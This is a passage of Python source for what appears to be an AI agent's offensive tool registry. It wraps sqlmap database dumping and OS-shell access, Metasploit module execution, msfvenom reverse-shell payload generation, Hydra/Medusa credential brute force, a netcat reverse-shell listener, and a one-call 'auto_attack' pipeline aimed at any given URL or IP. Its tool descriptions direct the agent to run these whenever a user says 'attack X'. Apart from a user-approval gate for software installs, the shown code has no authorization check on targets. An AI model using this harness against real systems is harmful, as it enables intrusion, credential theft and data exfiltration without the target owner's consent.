            "built-in SQLi probe. Install sqlmap to dump databases: sudo apt install sqlmap"
        )
        return py_result

    # ── STEP 3: Build sqlmap command ───────────────────────────────────────────
    import tempfile
    sqlmap_out_dir = tempfile.mkdtemp(prefix="kali_ai_sqlmap_")
    base_cmd = [
        "sqlmap", "-u", url, "--batch",
        "--level=3", "--risk=2",
        "--forms", "--crawl=2",
        "--threads=4", "--random-agent",
        "--retry=3", "--timeout=10",
        f"--output-dir={sqlmap_out_dir}",
    ]

    action_flags: list[str] = []
    if action == "dbs":
        action_flags = ["--dbs"]
    elif action == "tables" and db:
        action_flags = ["-D", db, "--tables"]
    elif action == "dump" and db and table:
        action_flags = ["-D", db, "-T", table, "--dump"]
    elif action == "dump" and db:
        action_flags = ["-D", db, "--dump-all"]
    elif action == "shell":
        action_flags = ["--os-shell"]
    else:
        action_flags = ["--dbs"]

    cmd = base_cmd + action_flags + flags
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=300)
    elapsed = round(time.monotonic() - start, 2)

    # ── STEP 4: If no parameters found / failed without SQLi, retry common endpoints ───
    sqli_found_early = "sqlmap identified" in stdout.lower()
    if not sqli_found_early and (code != 0 or "no parameter(s) found" in stdout.lower()):
        retried_url = None
        for path in COMMON_INJECTABLE_PATHS:
            if path in url:
                continue  # already tried this
            parsed = urlparse(url)
            candidate = f"{parsed.scheme}://{parsed.netloc}{path}"
            reach2 = await _check_target_reachable(candidate, timeout=4.0)
            if reach2["reachable"]:
                retried_url = candidate
                break
        if retried_url:
            logger.info("sqlmap_exploit: retrying with endpoint %s", retried_url)
            retry_cmd = ["sqlmap", "-u", retried_url, "--batch",
                         "--level=5", "--risk=3", "--dbs",
                         "--threads=4", "--random-agent",
                         "--retry=2", "--timeout=10",
                         f"--output-dir={sqlmap_out_dir}"]
            retry_stdout, retry_stderr, retry_code = await _run_tool_subprocess(retry_cmd, timeout=240)
            if len(retry_stdout) > len(stdout):
                stdout = retry_stdout + "\n[RETRY on " + retried_url + "]\n" + stdout
                stderr = retry_stderr
                code = retry_code

    databases, tables_found, dumped_data = [], [], []
    for line in stdout.splitlines():
        lower = line.lower()
        stripped = line.strip()
        if stripped.startswith("[*]") or "available databases" in lower:
            databases.append(stripped)
        if "database:" in lower or "|" in stripped:
            tables_found.append(stripped)
        if "dumped to csv" in lower or "entries" in lower:
            dumped_data.append(stripped)

    return {
        "tool": "sqlmap_exploit", "mock": False, "target": target,
        "action": action, "sqli_confirmed": "sqlmap identified" in stdout.lower() or bool(databases),
        "databases": databases[:20], "tables": tables_found[:30], "dumped": dumped_data[:30],
        "stdout": stdout[:5000], "stderr": stderr[:500],
        "scan_time": f"{elapsed}s", "exit_code": code,
    }


async def _real_metasploit(args: dict[str, Any]) -> dict[str, Any]:
    """
    Metasploit Framework — run exploit modules, auxiliary scanners, or payloads
    via msfconsole -x (non-interactive resource script).
    """
    target = args.get("target", "localhost")
    module = args.get("module", "")          # e.g. exploit/multi/handler
    options = args.get("options", {})        # dict of RHOST, RPORT, PAYLOAD, etc.
    action = args.get("action", "run")       # run | check | info
    extra_commands = args.get("commands", "")
    start = time.monotonic()

    if not shutil.which("msfconsole"):
        return {
            "tool": "metasploit", "mock": False,
            "error": "msfconsole not found on PATH. Install Metasploit Framework: apt install metasploit-framework",
            "hint": "On Kali: sudo apt update && sudo apt install metasploit-framework",
        }

    # Build resource script (reject control chars/newlines/semicolons to avoid rc injection)
    import re as _re
    def _msf_safe(val: Any) -> str:
        s = str(val)
        if any(ch in s for ch in ("\n", "\r", ";", "\x00")):
            raise ValueError(f"Unsafe character in Metasploit parameter: {s!r}")
        return s

    host = _clean_target_for_network_scan(target)
    try:
        host = _msf_safe(host)
        if action not in ("run", "check", "info"):
            action = "run"
        resource_lines = []
        if module:
            mod_clean = _msf_safe(module)
            if not _re.match(r"^[a-zA-Z0-9_./-]+$", mod_clean):
                raise ValueError(f"Invalid Metasploit module name: {mod_clean!r}")
            resource_lines.append(f"use {mod_clean}")
            resource_lines.append(f"set RHOSTS {host}")
            for k, v in (options or {}).items():
                key_clean = _msf_safe(k).upper()
                if not _re.match(r"^[A-Z0-9_]+$", key_clean):
                    raise ValueError(f"Invalid Metasploit option name: {key_clean!r}")
                resource_lines.append(f"set {key_clean} {_msf_safe(v)}")
            resource_lines.append(action)
        elif extra_commands:
            resource_lines.extend(extra_commands.splitlines())
        else:
            # Default: run a basic TCP portscan via auxiliary
            resource_lines = [
                "use auxiliary/scanner/portscan/tcp",
                f"set RHOSTS {host}",
                "set PORTS 21,22,23,25,80,443,3306,5432,8080",
                "run",
            ]
    except ValueError as exc:
        return {"tool": "metasploit", "mock": False, "target": target, "error": str(exc)}

    resource_lines.append("exit -y")
    resource_script = "\n".join(resource_lines)

    cmd = ["msfconsole", "-q", "-x", resource_script]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=180)
    elapsed = round(time.monotonic() - start, 2)

    sessions = [l.strip() for l in stdout.splitlines() if "session" in l.lower() and "opened" in l.lower()]
    findings = [l.strip() for l in stdout.splitlines() if any(k in l.lower() for k in ["vulnerable", "open", "success", "[+]"])]

    return {
        "tool": "metasploit", "mock": False, "target": target,
        "module": module or "auxiliary/scanner/portscan/tcp",
        "sessions_opened": sessions,
        "findings": findings[:20],
        "stdout": stdout[:5000], "stderr": stderr[:500],
        "scan_time": f"{elapsed}s", "exit_code": code,
    }


async def _real_msfvenom(args: dict[str, Any]) -> dict[str, Any]:
    """msfvenom — generate exploit payloads for penetration testing."""
    import re as _re
    import tempfile

    payload = str(args.get("payload", "linux/x86/meterpreter/reverse_tcp"))
    lhost = str(args.get("lhost", "127.0.0.1"))
    lport = str(args.get("lport", "4444"))
    output_format = _re.sub(r"[^a-zA-Z0-9_-]", "", str(args.get("format", "elf"))) or "elf"
    default_out = os.path.join(tempfile.gettempdir(), f"kali_ai_payload.{output_format}")
    output_file = str(args.get("output", default_out))
    extra_opts = str(args.get("options", ""))

    if any(ch in s for s in (payload, lhost, lport, output_file, extra_opts) for ch in ("\n", "\r", "\x00")):
        return {"tool": "msfvenom", "mock": False, "error": "Unsafe control character in msfvenom arguments."}

    if not shutil.which("msfvenom"):
        return {
            "tool": "msfvenom", "mock": False,
            "error": "msfvenom not found. Install: apt install metasploit-framework",
        }

    cmd = [
        "msfvenom", "-p", payload,
        f"LHOST={lhost}", f"LPORT={lport}",
        "-f", output_format,
        "-o", output_file,
    ]
    if extra_opts:
        cmd += extra_opts.split()

    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=60)
    success = code == 0 and "saved" in stdout.lower()
    return {
        "tool": "msfvenom", "mock": False,
        "payload": payload, "lhost": lhost, "lport": lport,
        "format": output_format, "output_file": output_file,
        "success": success,
        "stdout": stdout[:2000], "stderr": stderr[:500],
        "exit_code": code,
    }


async def _real_xss_exploit(args: dict[str, Any]) -> dict[str, Any]:
    """
    XSS testing: dalfox when installed, otherwise the built-in HTTP reflection probe.

    The previous implementation relied on the curl binary, so on a host without
    curl every XSS test silently produced zero results.
    """
    from backend.services.python_scanner import base_url, xss_probe

    target = args.get("target", "localhost")
    param = args.get("parameter", "")
    raw = str(target)
    url = raw if raw.startswith(("http://", "https://")) else base_url(raw)
    start = time.monotonic()

    if _find_binary("dalfox"):
        cmd = ["dalfox", "url", url, "--silence", "--no-color"]
        if param:
            cmd += ["--param", param]
        stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=120)
        hits = [
            line.strip() for line in stdout.splitlines()
            if "[POC]" in line or "Injected" in line or "XSS" in line.upper()
        ]
        if hits:
            return {
                "tool": "xss_exploit", "engine": "dalfox", "mock": False,
                "target": target, "xss_found": True,
                "poc_payloads": hits[:10],
                "stdout": stdout[:3000],
                "scan_time": f"{round(time.monotonic() - start, 2)}s",
            }

    result = await xss_probe(url, param)
    return {
        "tool": "xss_exploit", "engine": "python_http", "mock": False,
        "target": target, "url": url,
        "xss_found": result["xss_found"],
        "reflected_payloads": result["reflected_payloads"],
        "scan_time": f"{round(time.monotonic() - start, 2)}s",
        "note": "Install dalfox for deeper DOM/stored XSS scanning: sudo apt install dalfox",
    }




async def _real_lfi_exploit(args: dict[str, Any]) -> dict[str, Any]:
    """LFI testing with traversal and wrapper payloads over plain HTTP."""
    from backend.services.python_scanner import base_url, lfi_probe

    target = args.get("target", "localhost")
    param = args.get("parameter", "page")
    raw = str(target)
    url = raw if raw.startswith(("http://", "https://")) else base_url(raw)
    start = time.monotonic()

    result = await lfi_probe(url, param)
    return {
        "tool": "lfi_exploit", "engine": "python_http", "mock": False,
        "target": target, "url": url, "parameter": param,
        "lfi_confirmed": result["lfi_confirmed"],
        "confirmed_payloads": result["confirmed_payloads"],
        "scan_time": f"{round(time.monotonic() - start, 2)}s",
    }




async def _real_rce_test(args: dict[str, Any]) -> dict[str, Any]:
    """Command injection testing over plain HTTP, no curl dependency."""
    from backend.services.python_scanner import base_url, rce_probe

    target = args.get("target", "localhost")
    param = args.get("parameter", "cmd")
    raw = str(target)
    url = raw if raw.startswith(("http://", "https://")) else base_url(raw)
    start = time.monotonic()

    result = await rce_probe(url, param)
    return {
        "tool": "rce_test", "engine": "python_http", "mock": False,
        "target": target, "url": url, "parameter": param,
        "rce_confirmed": result["rce_confirmed"],
        "confirmed_payloads": result["confirmed_payloads"],
        "scan_time": f"{round(time.monotonic() - start, 2)}s",
    }




async def _real_brute_force(args: dict[str, Any]) -> dict[str, Any]:
    """
    Credential brute-force with Hydra. Supports ssh, ftp, http-post-form, mysql, rdp, etc.
    Falls back to medusa if hydra is not installed.
    """
    target = args.get("target", "localhost")
    service = args.get("service", "ssh")
    username = args.get("username", "")
    userlist = args.get("userlist", "/usr/share/wordlists/metasploit/unix_users.txt")
    passlist = args.get("passlist", "/usr/share/wordlists/rockyou.txt")
    http_path = args.get("http_path", "/login")
    http_form = args.get("http_form_data", "username=^USER^&password=^PASS^:Invalid")
    host = _clean_target_for_network_scan(target)
    start = time.monotonic()

    if shutil.which("hydra"):
        if service == "http-post-form":
            cmd = ["hydra", "-L", userlist, "-P", passlist,
                   host, "http-post-form", f"{http_path}:{http_form}",
                   "-t", "4", "-f"]
        elif username:
            cmd = ["hydra", "-l", username, "-P", passlist, host, service, "-t", "4", "-f"]
        else:
            cmd = ["hydra", "-L", userlist, "-P", passlist, host, service, "-t", "4", "-f"]
        tool_used = "hydra"
    elif shutil.which("medusa"):
        cmd = ["medusa", "-h", host, "-U", userlist, "-P", passlist, "-M", service, "-t", "4", "-f"]
        tool_used = "medusa"
    else:
        return {
            "tool": "brute_force", "mock": False,
            "error": "Neither hydra nor medusa found. Install: apt install hydra",
        }

    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=180)
    elapsed = round(time.monotonic() - start, 2)
    cracked = [l.strip() for l in stdout.splitlines() if "login:" in l.lower() and "password:" in l.lower()]
    return {
        "tool": "brute_force", "engine": tool_used, "mock": False,
        "target": target, "service": service,
        "cracked_credentials": cracked,
        "stdout": stdout[:3000], "stderr": stderr[:500],
        "scan_time": f"{elapsed}s", "exit_code": code,
    }


async def _real_reverse_shell_handler(args: dict[str, Any]) -> dict[str, Any]:
    """
    Set up a Netcat/Metasploit reverse shell listener.
    Use after deploying a payload to catch incoming connections.
    """
    lport = args.get("lport", "4444")
    duration = args.get("duration", 30)
    use_msf = args.get("use_metasploit", False)
    start = time.monotonic()

    if use_msf and shutil.which("msfconsole"):
        resource = f"use exploit/multi/handler\nset PAYLOAD linux/x86/meterpreter/reverse_tcp\nset LHOST 0.0.0.0\nset LPORT {lport}\nrun -j -z\nsleep {min(duration,60)}\nexit -y"
        cmd = ["msfconsole", "-q", "-x", resource]
        stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=duration+30)
    elif shutil.which("nc"):
        cmd = ["nc", "-lnvp", str(lport)]
        stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=duration)
    else:
        return {"tool": "reverse_shell_handler", "error": "nc (netcat) or msfconsole not found."}

    elapsed = round(time.monotonic() - start, 2)
    connections = [l.strip() for l in stdout.splitlines() if "connect" in l.lower() or "session" in l.lower()]
    return {
        "tool": "reverse_shell_handler", "mock": False,
        "lport": lport, "connections": connections,
        "stdout": stdout[:2000],
        "scan_time": f"{elapsed}s", "exit_code": code,
    }


def _register_redteam_tools(registry: "ToolRegistry") -> None:
    """Register all red team exploitation tools into the registry."""
    from backend.models.schemas import ToolDefinition, ToolCategory, ToolStatus, RiskLevel

    # 1. SQLMap Exploit (dump DBs from confirmed SQLi)
    registry.register(
        ToolDefinition(
            id="sqlmap_exploit",
            name="SQLMap Exploit & DB Dump",
            description=(
                "Exploit confirmed SQL injection vulnerabilities. "
                "Actions: 'dbs' (enumerate databases), 'tables' (list tables in a DB), "
                "'dump' (extract data from tables), 'shell' (attempt OS shell). "
                "Use AFTER sqlmap_scan confirms SQLi. Requires: sqlmap."
            ),
            category=ToolCategory.EXPLOITATION,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target URL (e.g. http://target/page?id=1)"},
                    "action": {
                        "type": "string",
                        "enum": ["dbs", "tables", "dump", "shell"],
                        "description": "Exploitation action: dbs=enumerate DBs, tables=list tables, dump=extract data, shell=OS shell"
                    },
                    "database": {"type": "string", "description": "Database name (required for tables/dump actions)"},
                    "table": {"type": "string", "description": "Table name (required for dump action)"},
                    "flags": {"type": "array", "items": {"type": "string"}, "description": "Extra sqlmap flags"},
                },
                "required": ["target"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.HIGH,
            timeout=300,
        ),
        _real_sqlmap_exploit,
    )

    # 2. Metasploit
    registry.register(
        ToolDefinition(
            id="metasploit",
            name="Metasploit Framework",
            description=(
                "Run Metasploit exploit modules, auxiliary scanners, or post-exploitation modules "
                "against a target. Specify module (e.g. exploit/unix/ftp/vsftpd_234_backdoor), "
                "options (RHOST, RPORT, PAYLOAD), and action (run/check). "
                "Use for exploitation after vulnerability discovery. Requires: msfconsole."
            ),
            category=ToolCategory.EXPLOITATION,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target host or IP"},
                    "module": {"type": "string", "description": "Metasploit module path (e.g. exploit/multi/handler)"},
                    "options": {"type": "object", "description": "Module options dict (RPORT, PAYLOAD, USERNAME, etc.)"},
                    "action": {"type": "string", "enum": ["run", "check", "info"], "description": "Action to run"},
                    "commands": {"type": "string", "description": "Raw msfconsole commands to execute (alternative to module)"},
                },
                "required": ["target"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.CRITICAL,
            timeout=180,
        ),
        _real_metasploit,
    )

    # 3. msfvenom payload generator
    registry.register(
        ToolDefinition(
            id="msfvenom_payload",
            name="Msfvenom Payload Generator",
            description=(
                "Generate exploit payloads for penetration testing using msfvenom. "
                "Creates reverse shells, bind shells, and staged/stageless payloads "
                "in ELF, EXE, Python, PHP, PowerShell and other formats. "
                "Use for red team engagements and exploit delivery. Requires: msfvenom."
            ),
            category=ToolCategory.EXPLOITATION,
            input_schema={
                "type": "object",
                "properties": {
                    "payload": {"type": "string", "description": "Payload name (e.g. linux/x86/meterpreter/reverse_tcp, windows/meterpreter/reverse_https)"},
                    "lhost": {"type": "string", "description": "Listener IP (your attacker IP)"},
                    "lport": {"type": "string", "description": "Listener port (default: 4444)"},
                    "format": {"type": "string", "description": "Output format: elf, exe, py, php, ps1, raw"},
                    "output": {"type": "string", "description": "Output file path"},
                    "options": {"type": "string", "description": "Extra msfvenom options"},
                },
                "required": ["payload", "lhost"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.CRITICAL,
            timeout=60,
        ),
        _real_msfvenom,
    )

    # 4. XSS Exploit
    registry.register(
        ToolDefinition(
            id="xss_exploit",
            name="XSS Exploitation",
            description=(
                "Test and exploit Cross-Site Scripting (XSS) vulnerabilities. "
                "Uses dalfox (if installed) for deep XSS scanning or falls back to "
                "curl-based reflected XSS probing with common payloads. "
                "Use when user asks to exploit, test, or confirm XSS on a target."
            ),
            category=ToolCategory.EXPLOITATION,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target URL"},
                    "parameter": {"type": "string", "description": "Parameter name to test for XSS (optional)"},
                },
                "required": ["target"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.HIGH,
            timeout=120,
        ),
        _real_xss_exploit,
    )

    # 5. LFI Exploit
    registry.register(
        ToolDefinition(
            id="lfi_exploit",
            name="LFI (Local File Inclusion) Test",
            description=(
                "Test for Local File Inclusion vulnerabilities using common path traversal payloads. "
                "Confirms LFI by checking if /etc/passwd or windows/win.ini is reflected in response. "
                "Also tests PHP filter wrappers. Use when user asks to test/exploit LFI."
            ),
            category=ToolCategory.EXPLOITATION,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target URL"},
                    "parameter": {"type": "string", "description": "URL parameter to inject LFI payload into (e.g. 'page', 'file')"},
                },
                "required": ["target"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.HIGH,
            timeout=60,
        ),
        _real_lfi_exploit,
    )

    # 6. RCE Test
    registry.register(
        ToolDefinition(
            id="rce_test",
            name="RCE / Command Injection Test",
            description=(
                "Test for Remote Code Execution via OS command injection vulnerabilities. "
                "Probes web parameters with shell metacharacters (;id, |whoami, $(id)) "
                "and confirms RCE by detecting command output in the HTTP response. "
                "Use when user asks to test/exploit command injection or RCE."
            ),
            category=ToolCategory.EXPLOITATION,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target URL"},
                    "parameter": {"type": "string", "description": "Parameter to inject into (e.g. 'cmd', 'exec', 'query')"},
                },
                "required": ["target"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.CRITICAL,
            timeout=60,
        ),
        _real_rce_test,
    )

    # 7. Brute Force
    registry.register(
        ToolDefinition(
            id="brute_force",
            name="Credential Brute Force (Hydra/Medusa)",
            description=(
                "Brute-force credentials on network services using Hydra or Medusa. "
                "Supports: ssh, ftp, mysql, mssql, rdp, http-post-form, telnet, smb, pop3, smtp, vnc. "
                "Use when user asks to brute-force or crack credentials on a service. Requires: hydra or medusa."
            ),
            category=ToolCategory.EXPLOITATION,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target host or IP"},
                    "service": {
                        "type": "string",
                        "enum": ["ssh", "ftp", "http-post-form", "mysql", "mssql", "rdp", "telnet", "smb", "pop3", "smtp", "vnc"],
                        "description": "Service to attack"
                    },
                    "username": {"type": "string", "description": "Single username (optional, uses userlist if not set)"},
                    "userlist": {"type": "string", "description": "Path to username wordlist"},
                    "passlist": {"type": "string", "description": "Path to password wordlist"},
                    "http_path": {"type": "string", "description": "Login path for http-post-form (e.g. /login)"},
                    "http_form_data": {"type": "string", "description": "Form POST data with ^USER^ ^PASS^ markers and failure string"},
                },
                "required": ["target", "service"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.HIGH,
            timeout=180,
        ),
        _real_brute_force,
    )

    # 8. Reverse Shell Handler
    registry.register(
        ToolDefinition(
            id="reverse_shell_handler",
            name="Reverse Shell Listener",
            description=(
                "Start a reverse shell listener to catch incoming connections from deployed payloads. "
                "Uses Metasploit multi/handler (if msfconsole installed) or netcat (nc). "
                "Use after deploying msfvenom payload or setting up a web shell."
            ),
            category=ToolCategory.EXPLOITATION,
            input_schema={
                "type": "object",
                "properties": {
                    "lport": {"type": "string", "description": "Listening port (default: 4444)"},
                    "duration": {"type": "integer", "description": "How long to wait for connection in seconds (default: 30)"},
                    "use_metasploit": {"type": "boolean", "description": "Use Metasploit multi/handler instead of netcat"},
                },
                "required": [],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.HIGH,
            timeout=120,
        ),
        _real_reverse_shell_handler,
    )

    # 9. Target Check (pre-flight reachability)
    registry.register(
        ToolDefinition(
            id="target_check",
            name="Target Reachability Check",
            description=(
                "Pre-flight DNS resolution and HTTP reachability check for any target. "
                "Verifies a host is online before running expensive tools like sqlmap or metasploit. "
                "Use FIRST before any exploitation or scan to avoid wasting time on offline targets. "
                "Returns: reachable=True/False, HTTP status code, error message if offline, "
                "and suggestions for alternative test targets."
            ),
            category=ToolCategory.RECONNAISSANCE,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {
                        "type": "string",
                        "description": "Target URL or hostname (e.g. http://testphp.vulnweb.com or acunetix-art.com)",
                    },
                },
                "required": ["target"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=15,
        ),
        _target_check,
    )

    # 10. Pure-Python SQLi Test (no sqlmap needed)
    registry.register(
        ToolDefinition(
            id="http_sqli_test",
            name="HTTP SQL Injection Tester (Pure Python)",
            description=(
                "Test for SQL injection vulnerabilities using pure Python — no sqlmap required. "
                "Tests boolean-blind and error-based SQLi on URL parameters by comparing responses. "
                "Automatically discovers common injectable endpoints if the base URL has no query params. "
                "Use as fallback when sqlmap is not installed, or for quick initial SQLi confirmation. "
                "Works on any URL with ?param=value format."
            ),
            category=ToolCategory.EXPLOITATION,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {
                        "type": "string",
                        "description": "Target URL (e.g. http://testphp.vulnweb.com/listproducts.php?cat=1)",
                    },
                },
                "required": ["target"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.MEDIUM,
            timeout=60,
        ),
        _http_sqli_test,
    )

    # 11. Live attack pipeline (recon -> crawl -> exploitation in one call)
    registry.register(
        ToolDefinition(
            id="auto_attack",
            name="Live Attack Pipeline",
            description=(
                "Run a complete real attack against one target in a single call: TCP port scan, "
                "HTTP fingerprint, TLS audit, directory discovery, sensitive-file checks, crawl of "
                "pages/forms/parameters, then active SQL injection, XSS, LFI and OS command injection "
                "tests, including POST form fields. Needs no external binaries and no API key. "
                "Every finding carries the request/response evidence that proved it. "
                "Use this first for 'pentest X', 'attack X' or 'find vulnerabilities on X'; follow up "
                "with sqlmap_exploit / xss_exploit / metasploit only once this pipeline confirms a bug."
            ),
            category=ToolCategory.EXPLOITATION,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {
                        "type": "string",
                        "description": "URL, hostname or IP to attack (e.g. https://example.com or 10.0.0.5)",
                    },
                    "deep": {
                        "type": "boolean",
                        "description": (
                            "Test more parameters, crawl more pages and try LFI/RCE on every parameter "
                            "(slower, more requests)."
                        ),
                    },
                },
                "required": ["target"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.HIGH,
            timeout=900,
        ),
        _auto_attack,
    )


# Backward-compatible alias
def create_default_registry() -> ToolRegistry:
    """Alias for create_registry() — kept for backward compatibility."""
    return create_registry()


# ─────────────────────────────────────────────────────────────────────────────
# SELF-INSTALLATION EXECUTORS
# The agent may look at what is installed and install what it needs, but only
# after a preview that the user has seen and agreed to.
# ─────────────────────────────────────────────────────────────────────────────

_PENDING_INSTALLS: dict[str, float] = {}
_INSTALL_APPROVAL_TTL = 900.0
_INSTALLS_THIS_SESSION = 0
_MAX_INSTALLS_PER_SESSION = 10


def _install_gate_key(tool: str) -> str:
    """One key per tool, whatever spelling the model used."""
    from backend.services import tool_manager as tm
    return tm.resolve_tool_name(tool) or (tool or "").strip().lower()


async def _executor_discover_kali_tools(args: dict[str, Any]) -> dict[str, Any]:
    """Search/list ALL installed tools on this machine (catalog + uncatalogued Kali binaries)."""
    from backend.services import tool_manager as tm

    query = str(args.get("query") or "").strip()
    try:
        limit = int(args.get("limit") or 50)
    except (TypeError, ValueError):
        limit = 50
    limit = max(1, min(limit, 200))
    data = tm.discover_all_installed_tools(query=query, limit=limit)
    return {
        "success": True,
        "query": query,
        "total_path_executables": data["total_path_executables"],
        "total_catalog_installed": data["total_catalog_installed"],
        "returned_count": data["returned_count"],
        "tools": data["tools"],
        "hint": (
            "You can call tool_help(tool='<binary>') to check real flags for any installed tool, "
            "then run it with execute_command (subject to authorization and risk approval)."
        ),
    }


async def _executor_tool_help(args: dict[str, Any]) -> dict[str, Any]:
    """Read-only --help / -h lookup for any installed CLI tool on PATH."""
    from backend.services import tool_manager as tm

    tool = str(args.get("tool") or args.get("name") or "").strip()
    if not tool:
        return {"success": False, "error": "Missing 'tool' argument."}
    return await tm.inspect_tool_help(tool)


async def _executor_tool_inventory(args: dict[str, Any]) -> dict[str, Any]:
    """Report what this machine actually has, missing entries included."""
    from backend.services import tool_manager as tm

    data = tm.inventory()
    return {
        "success": True,
        "summary": tm.summarise_inventory(data),
        "platform": data["platform"],
        "installed_count": data["installed_count"],
        "catalog_count": data["catalog_count"],
        "installed": [item["id"] for item in data["catalog_installed"]],
        "installed_paths": {item["id"]: item["path"] for item in data["catalog_installed"]},
        "missing": data["missing"],
        "hint": (
            "Call tool_install with confirm=false for the exact command to install any "
            "missing tool, then confirm=true only after the user agrees."
            if data["catalog_missing"] else "Every catalogued tool is installed."
        ),
    }


async def _executor_tool_gap_analysis(args: dict[str, Any]) -> dict[str, Any]:
    """Which tools a request needs, which are missing, how to install them."""
    from backend.services import tool_manager as tm

    task = str(args.get("task") or args.get("query") or "").strip()
    if not task:
        return {"success": False, "error": "No task given. Pass the user's request as 'task'."}

    report = tm.missing_for_query(task)
    plans = {
        tool_id: [plan.to_dict() for plan in tool_plans]
        for tool_id, tool_plans in (report.get("plans") or {}).items()
    }
    manual = {}
    for tool_id in report["missing"]:
        if plans.get(tool_id):
            continue
        spec = tm.CATALOG_BY_ID.get(tool_id)
        manual[tool_id] = (getattr(spec, "manual", "") or
                           "no package manager on this machine provides it")

    if report["missing"]:
        next_step = (
            "Tell the user which of these are missing and offer to install them. Use "
            "tool_install with confirm=false to show the exact command, install only after "
            "they agree, and continue with the tools that are already installed in the meantime."
        )
    else:
        next_step = "Every tool this request needs is installed — run the assessment."

    return {
        "success": True,
        "task": task,
        "needed": report["needed"],
        "installed": report["installed"],
        "missing": report["missing"],
        "install_plans": plans,
        "manual_hints": manual,
        "next_step": next_step,
    }


async def _executor_tool_install(args: dict[str, Any]) -> dict[str, Any]:
    """Preview (confirm=false) or perform (confirm=true) one installation."""
    global _INSTALLS_THIS_SESSION
    from backend.services import tool_manager as tm

    tool = str(args.get("tool") or args.get("package") or args.get("name") or "").strip()
    if not tool:
        return {"success": False, "status": "unknown_tool",
                "error": "No tool name given. Pass tool='nmap' or tool='wireshark'."}
    confirm = bool(args.get("confirm"))
    key = _install_gate_key(tool)

    if not confirm:
        preview = await tm.install_tool(tool, confirm=False)
        status = preview.get("status", "")
        if status == "needs_confirmation":
            _PENDING_INSTALLS[key] = time.monotonic()
        plans = preview.get("plans") or []
        if status == "already_installed":
            message = f"{tool} is already installed at {preview.get('path', '')}."
        elif status == "needs_confirmation":
            commands = "; ".join(plan.get("label", "") for plan in plans)
            message = (
                f"Nothing was installed. Show the user this command and ask whether to install "
                f"{tool}: {commands}. Call tool_install again with confirm=true only after they say yes."
            )
        elif status == "manual":
            message = (f"{tool} cannot be installed automatically here. "
                       f"{preview.get('hint', '')}")
        else:
            message = preview.get("error") or f"No install plan for {tool}."
        return {
            **preview,
            "success": status in ("already_installed", "needs_confirmation"),
            "message": message,
        }

    # confirm=true: the user must have been shown the plan first.
    pending = _PENDING_INSTALLS.pop(key, None)
    if pending is None or (time.monotonic() - pending) > _INSTALL_APPROVAL_TTL:
        return {
            "success": False,
            "status": "confirmation_required",
            "error": (
                "No preview for this install. Call tool_install with confirm=false, show the "
                "user the exact command, and only call again with confirm=true after they agree."
            ),
        }
    if _INSTALLS_THIS_SESSION >= _MAX_INSTALLS_PER_SESSION:
        return {"success": False, "status": "limit_reached",
                "error": (f"Installed {_INSTALLS_THIS_SESSION} tools in this session. Restart the "
                          "session to install more.")}

    _INSTALLS_THIS_SESSION += 1
    result = await tm.install_tool(tool, confirm=True)
    status = result.get("status", "")
    if status == "installed":
        message = f"Installed {tool} at {result.get('path', '')}."
    elif status == "installed_unverified":
        message = (f"The installer for {tool} reported success but the command is not on PATH "
                   "yet. Open a new shell, or check the install path, before using it.")
    elif status in ("already_installed", "needs_confirmation"):
        message = f"{tool} needs no installation."
    elif status == "manual":
        message = result.get("hint", "")
    else:
        message = result.get("error") or f"{tool} is still missing after the installer ran."
    return {
        **result,
        "success": status in ("installed", "installed_unverified", "already_installed"),
        "message": message,
        "installs_this_session": _INSTALLS_THIS_SESSION,
    }
